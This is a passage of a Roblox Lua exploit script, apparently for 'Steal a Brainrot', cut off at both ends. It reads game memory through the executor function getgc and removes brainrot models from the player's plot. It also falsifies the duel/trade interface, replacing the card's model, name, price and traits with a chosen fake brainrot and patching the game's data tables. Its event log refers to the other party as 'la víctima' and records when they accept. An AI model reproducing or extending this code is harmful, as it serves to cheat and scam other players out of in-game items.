    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return nil end

    local best, bestDist = nil, math.huge
    local hrpPos = hrp.Position

    for _, plot in ipairs(plots:GetChildren()) do
        if plot:IsA("Model") then
            local spawns = {}
            local spawn = plot:FindFirstChild("Spawn")
            if spawn then table.insert(spawns, spawn) end
            local mainRoot = plot:FindFirstChild("MainRoot")
            if mainRoot then table.insert(spawns, mainRoot) end
            local podiums = plot:FindFirstChild("AnimalPodiums")
            if podiums then
                for _, podium in ipairs(podiums:GetChildren()) do
                    local base = podium:FindFirstChild("Base")
                    if base then
                        local sp = base:FindFirstChild("Spawn")
                        if sp then table.insert(spawns, sp) end
                    end
                end
            end
            for _, sp in ipairs(spawns) do
                if sp:IsA("BasePart") then
                    local dist = (sp.Position - hrpPos).Magnitude
                    if dist < bestDist then
                        bestDist = dist
                        best = plot
                    end
                end
            end
        end
    end

    return best
end

local function GetPodiumPositions(plot)
    local positions = {}
    if not plot then return positions end
    local podiums = plot:FindFirstChild("AnimalPodiums")
    if not podiums then return positions end
    for _, podium in ipairs(podiums:GetChildren()) do
        local base = podium:FindFirstChild("Base")
        if base then
            local spawn = base:FindFirstChild("Spawn")
            if spawn and spawn:IsA("BasePart") then
                table.insert(positions, spawn.Position)
            end
        end
    end
    return positions
end

-- ── Base real vía Synchronizer Channel ───────────────────
local syncChannelClass = nil
local syncChannel = nil

local function FindSyncChannel()
    if syncChannel and type(syncChannel.CacheTable) == "table" then
        return syncChannel
    end
    syncChannel = nil
    if syncChannelClass == nil then
        local res = RequireRSChild("Packages.Synchronizer.Channel", 0.2)
        if res then syncChannelClass = res end
    end
    if not syncChannelClass then return nil end
    if type(getgc) ~= "function" then return nil end
    pcall(function()
        for _, v in getgc(true) do
            if type(v) == "table" and getmetatable(v) == syncChannelClass and v.Index == LocalPlayer then
                syncChannel = v
                break
            end
        end
    end)
    return syncChannel
end

local function GetSyncData()
    local ch = FindSyncChannel()
    if ch and type(ch.CacheTable) == "table" then return ch.CacheTable end
    return nil
end

local function GetPodiumEntries()
    local out = {}
    local data = GetSyncData()
    if not data then return out end
    local podiums = data["AnimalPodiums"]
    if type(podiums) ~= "table" then return out end
    for slotKey, animal in pairs(podiums) do
        if type(animal) == "table" and type(animal.Index) == "string" and animal.Index ~= "" then
            local traits = {}
            if type(animal.Traits) == "table" then
                for _, t in ipairs(animal.Traits) do traits[#traits + 1] = tostring(t) end
            end
            out[#out + 1] = {
                slot = tonumber(slotKey) or 0,
                name = animal.Index,
                mutation = type(animal.Mutation) == "string" and animal.Mutation or "None",
                traits = traits,
            }
        end
    end
    table.sort(out, function(a, b) return a.slot < b.slot end)
    return out
end

local function FormatBaseNames(entries)
    local names = {}
    for i, e in ipairs(entries) do
        if i > 16 then break end
        local label = e.name
        if e.mutation and e.mutation ~= "None" then
            label = label .. " [" .. e.mutation .. "]"
        end
        names[#names + 1] = label
    end
    return table.concat(names, ", "):sub(1, 380)
end

local function GetBaseBrainrots()
    local result = {}
    local seen = {}
    local plot = GetPlayerPlot()

    local function addModel(model)
        if not model or not model:IsA("Model") then return end
        if not IS_BRAINROT[model.Name] then return end
        if seen[model] then return end
        seen[model] = true
        result[#result + 1] = model
    end

    if plot then
        for _, descendant in ipairs(plot:GetDescendants()) do
            if descendant:IsA("Model") then addModel(descendant) end
        end
    end

    local podiumPositions = plot and GetPodiumPositions(plot) or {}
    local plotCFrame = nil
    if plot then pcall(function() plotCFrame = plot:GetPivot() end) end

    for _, child in ipairs(Workspace:GetChildren()) do
        if child:IsA("Model") and IS_BRAINROT[child.Name] and not seen[child] then
            local inPlot = false
            local okPivot, cf = pcall(function() return child:GetPivot() end)
            if okPivot and cf then
                for _, pos in ipairs(podiumPositions) do
                    if (cf.Position - pos).Magnitude < 12 then
                        inPlot = true
                        break
                    end
                end
                if not inPlot and plotCFrame and (cf.Position - plotCFrame.Position).Magnitude < 60 then
                    local hasHumanoid = child:FindFirstChildOfClass("Humanoid") ~= nil
                    local hasAnimator = child:FindFirstChildOfClass("AnimationController") ~= nil
                    if hasHumanoid or hasAnimator then inPlot = true end
                end
            end
            if inPlot then addModel(child) end
        end
    end

    return result
end

local function MutateBase(mutation, traits)
    mutation = NormalizeMutation(mutation)
    traits = NormalizeTraits(traits)
    if mutation == "" then
        PushEvent("mutate_failed", "Mutación requerida para mutar la base")
        return 0, 0
    end
    local models = GetBaseBrainrots()
    if #models == 0 then
        PushEvent("mutate_failed", "No se encontraron Brainrots en la base")
        return 0, 0
    end
    local mutated = 0
    for _, model in ipairs(models) do
        if ApplyMutationVisual(model, model.Name, mutation, true) then mutated = mutated + 1 end
        pcall(function()
            model:SetAttribute("ChocolaMutation", mutation)
            if #traits > 0 then model:SetAttribute("ChocolaTraits", table.concat(traits, ", ")) end
        end)
    end
    local traitText = #traits > 0 and (" + traits: " .. table.concat(traits, ", ")) or ""
    PushEvent("base_mutated", "Base mutada: " .. mutation .. traitText .. " en " .. mutated .. "/" .. #models .. " brainrot(s)")
    return mutated, #models
end

local function RemoveBrainrotsFromPlot()
    local plot = GetPlayerPlot()
    if not plot then return 0 end

    local count = 0
    local podiumPositions = GetPodiumPositions(plot)
    local modelsToCheck = {}
    for _, child in ipairs(Workspace:GetChildren()) do
        if child:IsA("Model") then
            table.insert(modelsToCheck, child)
        end
    end

    for _, model in ipairs(modelsToCheck) do
        local shouldRemove = false

        if model:GetAttribute("KVSpawned") == true then
            shouldRemove = true
        end

        if not shouldRemove and #podiumPositions > 0 then
            local okPivot, modelCFrame = pcall(function() return model:GetPivot() end)
            if okPivot and modelCFrame then
                for _, pos in ipairs(podiumPositions) do
                    if (modelCFrame.Position - pos).Magnitude < 8 then
                        shouldRemove = true
                        break
                    end
                end
            end
        end

        if not shouldRemove then
            local okPivot, modelCFrame = pcall(function() return model:GetPivot() end)
            local okPlot, plotCFrame = pcall(function() return plot:GetPivot() end)
            if okPivot and okPlot and modelCFrame and plotCFrame then
                local distFromPlot = (modelCFrame.Position - plotCFrame.Position).Magnitude
                if distFromPlot < 60 then
                    local hasHumanoid = model:FindFirstChildOfClass("Humanoid") ~= nil
                    local hasAnimator = model:FindFirstChildOfClass("AnimationController") ~= nil
                    local nameMatches = false
                    for _, brainrotName in ipairs(ALL_BRAINROTS) do
                        if model.Name == brainrotName then
                            nameMatches = true
                            break
                        end
                    end
                    if hasHumanoid or hasAnimator or nameMatches then
                        shouldRemove = true
                    end
                end
            end
        end

        if not shouldRemove then
            local parent = model.Parent
            while parent do
                if parent:IsA("Model") and parent.Name == "AnimalPodiums" then
                    shouldRemove = true
                    break
                end
                parent = parent.Parent
            end
        end

        if shouldRemove then
            local okDestroy = pcall(function() model:Destroy() end)
            if okDestroy then count = count + 1 end
        end
    end

    return count
end

-- ── GUI DEL DUELO ────────────────────────────────────────
local function FindDuelGUI()
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    if not pg then return nil end

    local screenGui = pg:FindFirstChild("DuelsMachineSession")
    if not screenGui then
        for _, child in ipairs(pg:GetChildren()) do
            if child:IsA("ScreenGui") and child.Name == "DuelsMachineSession" then
                screenGui = child
                break
            end
        end
    end
    if not screenGui then return nil end

    local inner = screenGui:FindFirstChild("DuelsMachineSession")
    if not inner then return nil end

    return {
        screenGui = screenGui,
        inner = inner,
        main = inner:FindFirstChild("Main"),
        other = inner:FindFirstChild("Other"),
    }
end

local function GetViewportData(section)
    if not section then return nil end
    local item = section:FindFirstChild("Item")
    if not item then return nil end
    local vp = item:FindFirstChild("ViewportFrame")
    if not vp then return nil end
    local title = item:FindFirstChild("Title")
    local cash = item:FindFirstChild("Cash")
    return {
        section = section,
        item = item,
        viewport = vp,
        title = title,
        cash = cash,
        name = title and title.Text or "Unknown",
    }
end

local function CloneSharedModel(shared)
    if not shared then return nil end
    local ok, clone = pcall(function() return shared:Clone() end)
    if ok and clone and clone:IsA("Model") then
        pcall(function() clone:SetAttribute("__AssetDescendantCount", nil) end)
        return clone
    end
    return nil
end

-- Variantes del nombre para encontrar el modelo por nombre (igual que Chocola Finder).
local function AnimalNameVariants(name)
    local list, seen = {}, {}
    local function add(value)
        if type(value) == "string" and value ~= "" and not seen[value] then
            seen[value] = true
            list[#list + 1] = value
        end
    end
    add(name)
    add((string.gsub(name, "[%s%p]", "")))
    add((string.gsub(name, "['’]", "")))
    add((string.gsub(name, "[%s%p]", "_")))
    add((string.gsub(name, "%s+", "")))
    add((string.gsub(name, "[%s%p]", " ")))
    return list
end

local function FindModelInFolder(folder, candidate)
    if not folder then return nil end
    local direct = folder:FindFirstChild(candidate)
    if direct and direct:IsA("Model") then return direct end
    return nil
end

-- Busca el modelo por nombre con BrainrotAssets.getModel (streaming por nombre),
-- sin llamar Shared.Animals ni Trove.
local function FindBrainrotModelSync(name, timeout)
    if type(name) ~= "string" or name == "" then return nil end
    ResolveNativeModules()
    timeout = timeout or 4
    local variants = AnimalNameVariants(name)
    if BrainrotAssets then
        if type(BrainrotAssets.getModel) == "function" then
            for index, candidate in ipairs(variants) do
                if type(BrainrotAssets.preload) == "function" then
                    pcall(function() BrainrotAssets.preload({ candidate }) end)
                end
                local wait = index == 1 and timeout or 1.5
                local ok, model = pcall(function() return BrainrotAssets.getModel(candidate, wait) end)
                if ok and model then return model, candidate end
            end
        end
        if type(BrainrotAssets.getModelBestEffort) == "function" then
            local ok, model = pcall(function() return BrainrotAssets.getModelBestEffort(name, nil, timeout) end)
            if ok and model then return model, name end
        end
        if type(BrainrotAssets.getBakedModel) == "function" then
            local ok, model = pcall(function() return BrainrotAssets.getBakedModel(name, timeout) end)
            if ok and model then return model, name end
        end
    end
    local ok, cached, resolvedCandidate = pcall(function()
        local models = RS:FindFirstChild("Models")
        if not models then return nil, nil end
        local animals = models:FindFirstChild("Animals")
        local baked = models:FindFirstChild("BakedAnimals")
        for _, candidate in ipairs(variants) do
            local found = FindModelInFolder(animals, candidate) or FindModelInFolder(baked, candidate)
            if found then return found, candidate end
        end
        return nil, nil
    end)
    if ok and cached then return cached, resolvedCandidate or name end
    return nil
end

local function NormalizeKey(text)
    return (string.lower(tostring(text or "")):gsub("[%s%p]", ""))
end

local animalDataCache = nil
local mutationDataCache = nil
local traitsDataCache = nil

local function GetAnimalsData()
    if type(animalDataCache) ~= "table" then
        local data = RequireRSChild("Datas.Animals", 0.2)
        if type(data) == "table" then animalDataCache = data end
    end
    return type(animalDataCache) == "table" and animalDataCache or nil
end

local function ResolveAnimalEntry(name)
    local data = GetAnimalsData()
    if not data then return nil end
    local entry = data[name]
    if type(entry) == "table" then return entry end
    local want = NormalizeKey(name)
    for key, value in pairs(data) do
        if type(key) == "string" and type(value) == "table" then
            if NormalizeKey(key) == want then return value end
            for _, field in ipairs({ "DisplayName", "Name", "Display" }) do
                local text = value[field]
                if type(text) == "string" and NormalizeKey(text) == want then
                    return value
                end
            end
        end
    end
    return nil
end

local function GetDisplayName(name)
    local entry = ResolveAnimalEntry(name)
    if type(entry) == "table" then
        return tostring(entry.DisplayName or entry.Name or name)
    end
    return tostring(name)
end

local function GetGeneration(name, mutation, traits)
    local entry = ResolveAnimalEntry(name)
    if type(entry) ~= "table" then return 0 end
    local base = tonumber(entry.Generation) or tonumber(entry.Gen)
        or tonumber(entry.Income) or tonumber(entry.GenerationValue)
        or tonumber(entry.Money) or tonumber(entry.Production)
    if not base then
        local gameData = RequireRSChild("Datas.Game", 0.2)
        local modifier = type(gameData) == "table" and gameData.Game and tonumber(gameData.Game.AnimalGanerationModifier)
        local price = tonumber(entry.Price) or tonumber(entry.Cost) or tonumber(entry.Value)
        if price then base = price * (modifier or 1) end
    end
    if not base then return 0 end

    local multiplier = 1
    if mutation and mutation ~= "" and mutation ~= "None" then
        if type(mutationDataCache) ~= "table" then
            local data = RequireRSChild("Datas.Mutations", 0.2)
            if type(data) == "table" then mutationDataCache = data end
        end
        if type(mutationDataCache) == "table" then
            local row = mutationDataCache[mutation]
            if type(row) ~= "table" then
                local want = NormalizeKey(mutation)
                for key, value in pairs(mutationDataCache) do
                    if type(key) == "string" and NormalizeKey(key) == want then
                        row = value
                        break
                    end
                end
            end
            if type(row) == "table" then
                multiplier = multiplier + (tonumber(row.Modifier) or tonumber(row.Multipler) or 0)
            end
        end
    end

    if type(traits) == "table" and #traits > 0 then
        if type(traitsDataCache) ~= "table" then
            local data = RequireRSChild("Datas.Traits", 0.2)
            if type(data) == "table" then traitsDataCache = data end
        end
        if type(traitsDataCache) == "table" then
            local sleepy = false
            for _, traitName in ipairs(traits) do
                local cleanName = tostring(traitName)
                if cleanName == "Sleepy" then
                    sleepy = true
                else
                    local row = traitsDataCache[cleanName]
                    if type(row) ~= "table" then
                        local want = NormalizeKey(cleanName)
                        for key, value in pairs(traitsDataCache) do
                            if type(key) == "string" and NormalizeKey(key) == want then
                                row = value
                                break
                            end
                        end
                    end
                    if type(row) == "table" then
                        multiplier = multiplier + (tonumber(row.MultiplierModifier) or tonumber(row.Modifier) or 0)
                    end
                end
            end
            if sleepy then multiplier = multiplier * 0.5 end
        end
    end

    return math.floor(base * multiplier + 0.5)
end

local function FormatGen(gen)
    if type(gen) ~= "number" or gen <= 0 then return "$—" end
    local suffixes = { "", "K", "M", "B", "T", "Qa", "Qi", "Sx", "Sp", "Oc" }
    local tier = math.clamp(math.floor(math.log10(gen) / 3), 0, #suffixes - 1)
    if tier == 0 then return "$" .. tostring(math.floor(gen)) .. "/s" end
    return "$" .. string.format("%.1f", gen / (1000 ^ tier)) .. suffixes[tier + 1] .. "/s"
end

local function PriceText(name, mutation, traits)
    local gen = GetGeneration(name, mutation, traits)
    if gen and gen > 0 then return FormatGen(gen) end
    return "$—"
end

local function ClearViewport(viewport)
    if not viewport then return end
    for _, child in ipairs(viewport:GetChildren()) do
        pcall(function() child:Destroy() end)
    end
end

local function SpoofVisualKey(name, mutation)
    return tostring(name or "") .. "|" .. tostring(mutation or "None")
end

local function ViewportHasSpoofVisual(viewport, visualKey)
    if not viewport or visualKey == nil then return false end
    local ok = pcall(function()
        local ownWorld = nil
        local ownCamera = nil
        for _, child in ipairs(viewport:GetChildren()) do
            if child:IsA("WorldModel") then
                if ownWorld or child:GetAttribute("__ChocolaVisualWorld") ~= true
                    or child:GetAttribute("__ChocolaVisualKey") ~= visualKey then
                    error("foreign_world")
                end
                ownWorld = child
            elseif child:IsA("Camera") then
                if ownCamera or child:GetAttribute("__ChocolaVisualCamera") ~= true
                    or child:GetAttribute("__ChocolaVisualKey") ~= visualKey then
                    error("foreign_camera")
                end
                ownCamera = child
            else
                error("foreign_child")
            end
        end
        if not ownWorld or not ownCamera then error("missing_container") end
        if viewport.CurrentCamera ~= ownCamera then error("camera_changed") end
        local ownModel = nil
        for _, d in ipairs(ownWorld:GetDescendants()) do
            if d:IsA("WorldModel") then
                error("nested_world")
            elseif d:IsA("Model") then
                if not ownModel and d:GetAttribute("__ChocolaVisual") == true
                    and d:GetAttribute("__ChocolaVisualKey") == visualKey then
                    ownModel = d
                end
            end
        end
        if not ownModel then error("missing_model") end
        for _, d in ipairs(ownWorld:GetDescendants()) do
            if d:IsA("Model") and not d:IsA("WorldModel") and d ~= ownModel
                and not d:IsDescendantOf(ownModel) then
                error("foreign_model")
            end
        end
    end)
    return ok
end

local function IsOwnedVisualTree(viewport, node)
    local cur = node
    local depth = 0
    while cur and cur ~= viewport and depth < 16 do
        if cur:GetAttribute("__ChocolaVisual") == true
            or cur:GetAttribute("__ChocolaVisualWorld") == true
            or cur:GetAttribute("__ChocolaVisualCamera") == true then
            return true
        end
        cur = cur.Parent
        depth = depth + 1
    end
    return false
end

local function PlayIdleAnimation(model, animal)
    local anims = RS:FindFirstChild("Animations")
    local animalsFolder = anims and anims:FindFirstChild("Animals")
    local folder = animalsFolder and animalsFolder:FindFirstChild(animal)
    local idle = folder and folder:FindFirstChild("Idle")
    if not idle then return end
    local controller = model:FindFirstChild("AnimationController")
    if not controller then
        controller = Instance.new("AnimationController")
        controller.Parent = model
    end
    local animator = controller:FindFirstChildOfClass("Animator")
    if not animator then
        animator = Instance.new("Animator")
        animator.Parent = controller
    end
    local ok, track = pcall(function() return animator:LoadAnimation(idle) end)
    if ok and track then
        track.Looped = true
        track:Play(0)
    end
end

local function PlaceBrainrotInViewport(viewport, modelName, mutation, sharedModel, animName)
    if not viewport then return false end
    ClearViewport(viewport)

    local shared = sharedModel
    local resolvedName = animName
    if not shared then
        shared, resolvedName = FindBrainrotModelSync(modelName, 4)
    end
    if type(resolvedName) ~= "string" or resolvedName == "" then resolvedName = modelName end

    local model = CloneSharedModel(shared)
    if not model then return false end
    local visualKey = SpoofVisualKey(modelName, mutation)
    pcall(function()
        model:SetAttribute("__ChocolaVisual", true)
        model:SetAttribute("__ChocolaVisualKey", visualKey)
    end)

    if not model.PrimaryPart then
        local root = model:FindFirstChild("HumanoidRootPart", true)
            or model:FindFirstChild("RootPart", true)
            or model:FindFirstChild("Handle", true)
        if root and root:IsA("BasePart") then model.PrimaryPart = root end
    end

    if mutation and mutation ~= "" and mutation ~= "None" then
        ApplyMutationVisual(model, resolvedName, mutation, true)
    end

    pcall(function()
        viewport.Ambient = Color3.fromRGB(215, 235, 255)
        viewport.LightColor = Color3.fromRGB(255, 255, 255)
        viewport.LightDirection = Vector3.new(-0.4, -1, -0.6)
    end)

    local worldModel = Instance.new("WorldModel")
    pcall(function()
        worldModel:SetAttribute("__ChocolaVisualWorld", true)
        worldModel:SetAttribute("__ChocolaVisualKey", visualKey)
    end)
    worldModel.Parent = viewport

    local camera = Instance.new("Camera")
    camera.FieldOfView = 50
    pcall(function()
        camera:SetAttribute("__ChocolaVisualCamera", true)
        camera:SetAttribute("__ChocolaVisualKey", visualKey)
    end)
    camera.Parent = viewport
    pcall(function() viewport.CurrentCamera = camera end)

    model.Parent = worldModel

    -- Encuadre igual que Chocola Finder / tarjeta del juego:
    -- cámara en el espacio local del modelo (3/4 frente-arriba), sin rotar el modelo.
    local okFrame = pcall(function()
        local _, size = model:GetBoundingBox()
        local pivot = model.PrimaryPart and model.PrimaryPart.CFrame or model:GetPivot()
        local maximum = math.max(size.X, size.Y, size.Z)
        local radius = maximum * 0.5
        if radius <= 0 then radius = 2 end
        local fov = VIEW_TUNE.fov or 50
        camera.FieldOfView = fov
        local distance = radius / math.tan(math.rad(fov) * 0.5) * 0.8 + maximum * 0.5
        distance = distance * (VIEW_TUNE.zoom or 1.0)
        local unit = Vector3.new(-1, 0.25, -1).Unit
        local eye = (pivot * CFrame.new(unit * distance)).Position
        camera.CFrame = CFrame.lookAt(eye, pivot.Position)
    end)
    if not okFrame then
        camera.CFrame = CFrame.lookAt(Vector3.new(-7, 3, -7), Vector3.zero)
    end

    -- Animación Idle como Chocola Finder: sin anclar las partes para que el Animator mueva el rig.
    PlayIdleAnimation(model, resolvedName)

    return true
end

local function SwapBrainrot(section, newName, slotName, mutation, traits)
    if not section then return false, 0 end
    local data = GetViewportData(section)
    if not data or not data.viewport or not data.title or not data.cash then
        return false, 0
    end

    local removed = RemoveBrainrotsFromPlot()
    local success = PlaceBrainrotInViewport(data.viewport, newName, mutation)
    if success then
        data.title.Text = newName
        data.cash.Text = PriceText(newName)
        BroadcastChoice(slotName or "Main", newName, mutation, traits)
        return true, removed
    end
    return false, 0
end

-- ── PANEL DE OFERTA EN LA UI NATIVA DEL JUEGO ───────────
local offer = { active = false, brainrot = "", price = "", mutation = "", traits = {}, selected = false, uuid = "", shownAt = 0, mode = "duel", oneOfOne = false, items = {} }
local nativeState = {
    hookedApplyName = false,
    hookedButtons = false,
    listCard = nil,
    listCleanup = nil,
    listConnection = nil,
    mainHandle = nil,
    mainFallback = false,
    attachToken = 0,
    lastAppliedAt = 0,
    lastListErrorAt = 0,
    mountedKey = nil,
    pendingKey = nil,
    pendingAt = 0,
    failedKey = nil,
    failedAt = 0,
    hookedViewport = nil,
    viewportConn = nil,
    viewportCamConn = nil,
    patched = {},
    traitClones = {},
    hiddenTraits = {},
    originalMain = nil,
    lastAppliedKey = nil,
}

local function CopyTraitsList(list)
    local out = {}
    if type(list) == "table" then
        for _, t in ipairs(list) do out[#out + 1] = tostring(t) end
    end
    return out
end

local function MakeFakeBrainrot()
    return {
        Index = offer.brainrot,
        Mutation = offer.mutation ~= "" and offer.mutation or "None",
        Traits = CopyTraitsList(offer.traits),
        UUID = offer.uuid,
    }
end

local function GetDuelsNativeUI()
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    if not pg then return nil end
    local sg = pg:FindFirstChild("DuelsMachineSession")
    if not sg then return nil end
    local inner = sg:FindFirstChild("DuelsMachineSession")
    if not inner then return nil end
    return {
        screen = sg,
        inner = inner,
        main = inner:FindFirstChild("Main"),
        other = inner:FindFirstChild("Other"),
        scrolling = inner:FindFirstChild("ScrollingFrame"),
        mode = inner:FindFirstChild("Mode"),
        your = inner:FindFirstChild("Your"),
    }
end

local function IsNativeMainTitle(titleLabel)
    if not titleLabel then return false end
    local p = titleLabel
    local sawItem = false
    local depth = 0
    while p and depth < 8 do
        depth = depth + 1
        if p.Name == "Item" and p:IsA("GuiObject") then sawItem = true end
        if p.Name == "Main" and sawItem and p:IsA("GuiObject") then
            local parent = p.Parent
            return parent ~= nil and parent.Name == "DuelsMachineSession"
        end
        p = p.Parent
    end
    return false
end

local function NativePriceText(brainrot)
    if offer.price and offer.price ~= "" then return offer.price end
    return PriceText(brainrot.Index, brainrot.Mutation, brainrot.Traits)
end

local function CleanupNativeHandle(handle)
    if not handle then return end
    pcall(function()
        if type(handle) == "function" then
            handle()
        elseif type(handle) == "table" and type(handle.Destroy) == "function" then
            handle:Destroy()
        end
    end)
end

local function ClearSpoofTraits(item)
    for _, obj in ipairs(nativeState.traitClones) do
        pcall(function() obj:Destroy() end)
    end
    nativeState.traitClones = {}
    for _, obj in ipairs(nativeState.hiddenTraits) do
        pcall(function() if obj.Parent then obj.Visible = true end end)
    end
    nativeState.hiddenTraits = {}
end

local function ApplySpoofTraits(item, traits)
    ClearSpoofTraits(item)
    if not item then return end
    ResolveNativeModules()
    local traitsFrame = item:FindFirstChild("Traits")
    if not traitsFrame then return end
    local template = traitsFrame:FindFirstChild("Template")
    for _, child in ipairs(traitsFrame:GetChildren()) do
        if child ~= template and child:IsA("GuiObject") and child.Visible then
            child.Visible = false
            nativeState.hiddenTraits[#nativeState.hiddenTraits + 1] = child
        end
    end
    for _, traitName in ipairs(traits or {}) do
        local icon = nil
        if NativeTraits and NativeTraits[traitName] then icon = NativeTraits[traitName].Icon end
        icon = icon or TRAIT_ICONS[traitName]
        if template and icon then
            local clone = template:Clone()
            clone.Name = traitName
            clone.Visible = true
            pcall(function() clone.Image = icon end)
            pcall(function() clone:SetAttribute("ChocolaSpoofTrait", true) end)
            clone.Parent = traitsFrame
            nativeState.traitClones[#nativeState.traitClones + 1] = clone
        end
    end
end

local function IsAttachPending(visualKey)
    local now = tick()
    local pendingAt = tonumber(nativeState.pendingAt) or 0
    if nativeState.pendingKey == visualKey and now - pendingAt < 8 then return true end
    local failedAt = tonumber(nativeState.failedAt) or 0
    if nativeState.failedKey == visualKey and now - failedAt < 5 then return true end
    return false
end

local function AttachNativeModel(viewport, brainrot)
    if not viewport or type(brainrot) ~= "table" or type(brainrot.Index) ~= "string" or brainrot.Index == "" then
        return false
    end
    local name = brainrot.Index
    local mutation = brainrot.Mutation
    local mountKey = SpoofVisualKey(name, mutation)
    if IsAttachPending(mountKey) then return true end
    local token = (nativeState.attachToken or 0) + 1
    nativeState.attachToken = token
    nativeState.mainHandle = nil
    nativeState.mountedKey = nil
    nativeState.pendingKey = mountKey
    nativeState.pendingAt = tick()
    pcall(ClearViewport, viewport)

    -- Lógica manual (Duel Spoofer): modelo por nombre con BrainrotAssets y
    -- montaje propio en el ViewportFrame. Sin AttachOnViewportWithOptimizations/Trove.
    task.spawn(function()
        local shared, resolvedName = FindBrainrotModelSync(name, 5)
        if nativeState.attachToken ~= token then return end
        if not shared then
            if nativeState.pendingKey == mountKey then nativeState.pendingKey = nil end
            nativeState.failedKey = mountKey
            nativeState.failedAt = tick()
            PushEvent("model_missing", "Modelo no encontrado por nombre: " .. tostring(name))
            return
        end
        local ok, placed = pcall(PlaceBrainrotInViewport, viewport, name, mutation, shared, resolvedName or name)
        if nativeState.attachToken ~= token then return end
        if nativeState.pendingKey == mountKey then nativeState.pendingKey = nil end
        if not ok or not placed then
            nativeState.failedKey = mountKey
            nativeState.failedAt = tick()
            PushEvent("model_failed", "No se pudo colocar el modelo: " .. tostring(name))
            return
        end
        if nativeState.failedKey == mountKey then nativeState.failedKey = nil end
        nativeState.mountedKey = mountKey
        nativeState.mainFallback = true
        nativeState.lastAppliedAt = tick()
    end)
    return true
end

local function ApplyTitleText(titleLabel, brainrot)
    if not titleLabel or not brainrot then return end
    local shown = GetDisplayName(brainrot.Index)
    pcall(function()
        titleLabel.RichText = false
        titleLabel.Text = shown
    end)
end

local function ApplyFakeToCard(container, brainrot)
    if not container then return false end
    local item = container:FindFirstChild("Item")
    if not item then return false end
    local title = item:FindFirstChild("Title")
    local cash = item:FindFirstChild("Cash")
    local viewport = item:FindFirstChild("ViewportFrame")

    if title then ApplyTitleText(title, brainrot) end
    if cash then
        pcall(function() cash.Text = NativePriceText(brainrot) end)
    end
    if viewport then
        local mountKey = SpoofVisualKey(brainrot.Index, brainrot.Mutation)
        local hasModel = ViewportHasSpoofVisual(viewport, mountKey)
        if not hasModel then
            if IsAttachPending(mountKey) then
                -- Si el juego puso su modelo real mientras carga el visual,
                -- se quita de inmediato para que no se vea el original.
                pcall(ClearViewport, viewport)
            else
                AttachNativeModel(viewport, brainrot)
            end
        end
    end
    ApplySpoofTraits(item, brainrot.Traits)
    pcall(function()
        nativeState.lastAppliedKey = offer.brainrot .. "|" .. brainrot.Mutation .. "|" .. tostring(offer.price) .. "|" .. table.concat(brainrot.Traits, ",")
        nativeState.lastAppliedAt = tick()
    end)
    return true
end

local function RestorePatchedBrainrots()
    for bt, original in pairs(nativeState.patched) do
        pcall(function()
            bt.Index = original.Index
            bt.Mutation = original.Mutation
            bt.Traits = original.Traits
            if original.UUID ~= nil then bt.UUID = original.UUID end
        end)
    end
    nativeState.patched = {}
end

local function PatchBrainrotForMain(brainrot)
    if type(brainrot) ~= "table" then return end
    if not nativeState.patched[brainrot] then
        nativeState.patched[brainrot] = {
            Index = brainrot.Index,
            Mutation = brainrot.Mutation,
            Traits = brainrot.Traits,
            UUID = brainrot.UUID,
        }
    end
    pcall(function()
        brainrot.Index = offer.brainrot
        brainrot.Mutation = offer.mutation ~= "" and offer.mutation or "None"
        brainrot.Traits = CopyTraitsList(offer.traits)
        if brainrot.UUID ~= nil then brainrot.UUID = offer.uuid end
    end)
end

local function EnsureNativeHooks()
    -- BrainrotCard devuelve una tabla readonly (table.freeze): no se hookea.
    -- La tarjeta se mantiene con ApplyNativeMainSpoof + vigilante.
    return false
end

local ApplyNativeMainSpoof

local function HookNativeButtons(ui)
    if not ui or not ui.inner then return end
    if not nativeState.hookedButtonRefs then
        nativeState.hookedButtonRefs = setmetatable({}, { __mode = "k" })
    end
    local function bind(btn, kind)
        if not btn or not btn:IsA("GuiButton") then return end
        if nativeState.hookedButtonRefs[btn] then return end
        nativeState.hookedButtonRefs[btn] = true
        pcall(function()
            btn.Activated:Connect(function()
                if not offer.active or offer.mode == "trade" then return end
                if kind == "ready" then
                    offer.selected = true
                    PushEvent("accepted", "La víctima aceptó en la UI del juego: " .. offer.brainrot)
                else
                    PushEvent("declined", "La víctima canceló en la UI del juego: " .. offer.brainrot)
                end
                if ApplyNativeMainSpoof then
                    task.spawn(function()
                        pcall(ApplyNativeMainSpoof)
                        task.wait(0.25)
                        if offer.active then pcall(ApplyNativeMainSpoof) end
                        task.wait(0.45)
                        if offer.active then pcall(ApplyNativeMainSpoof) end
                    end)
                end
            end)
        end)
    end
    for _, btn in ipairs(ui.inner:GetDescendants()) do
        if btn:IsA("GuiButton") then
            if btn.Name == "Ready" then
                bind(btn, "ready")
            elseif btn.Name == "Cancel" then
                bind(btn, "cancel")
            end
        end
    end
end

local function RemoveSpoofListCard()
    if nativeState.listConnection then
        pcall(function() nativeState.listConnection:Disconnect() end)
        nativeState.listConnection = nil
    end
    if nativeState.listCard then
        pcall(function() nativeState.listCard:Destroy() end)
        nativeState.listCard = nil
    end
    if nativeState.listCleanup then
        CleanupNativeHandle(nativeState.listCleanup)
        nativeState.listCleanup = nil
    end
end

ApplyNativeMainSpoof = function()
    local ui = GetDuelsNativeUI()
    if not ui or not ui.other then return false end
    EnsureNativeHooks()
    HookNativeButtons(ui)
    local target = ui.other
    if not nativeState.originalMain and target.Visible then
        local item = target:FindFirstChild("Item")
        if item then
            local t = item:FindFirstChild("Title")
            local c = item:FindFirstChild("Cash")
            nativeState.originalMain = { title = t and t.Text or nil, cash = c and c.Text or nil }
        end
    end
    if nativeState.mainHandle then
        CleanupNativeHandle(nativeState.mainHandle)
        nativeState.mainHandle = nil
    end
    if nativeState.mainFallback then
        local currentKey = SpoofVisualKey(offer.brainrot, offer.mutation ~= "" and offer.mutation or "None")
        if nativeState.mountedKey ~= currentKey then
            local item = target:FindFirstChild("Item")
            local vp = item and item:FindFirstChild("ViewportFrame")
            if vp then ClearViewport(vp) end
            nativeState.mountedKey = nil
            nativeState.pendingKey = nil
            nativeState.pendingAt = 0
        end
        nativeState.mainFallback = false
    end
    return ApplyFakeToCard(target, MakeFakeBrainrot())
end

local function HookViewportChanges(viewport)
    if nativeState.hookedViewport == viewport and nativeState.viewportConn then return end
    if nativeState.viewportConn then
        pcall(function() nativeState.viewportConn:Disconnect() end)
        nativeState.viewportConn = nil
    end
    if nativeState.viewportCamConn then
